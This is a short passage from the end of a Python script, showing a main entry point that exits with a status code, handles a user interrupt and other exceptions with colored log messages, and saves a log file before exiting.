    log(f"{C.C}═══════════════════════════════════════{C.X}")
    return 0


if __name__ == "__main__":
    code = 0
    try:
        code = main()
    except KeyboardInterrupt:
        log(f"\n{C.R}Stopped by user.{C.X}")
        code = 130
    except Exception:
        log(f"{C.R}FATAL ERROR:{C.X}\n{traceback.format_exc()}")
        code = 1
    finally:
        save_log()
    sys.exit(code)
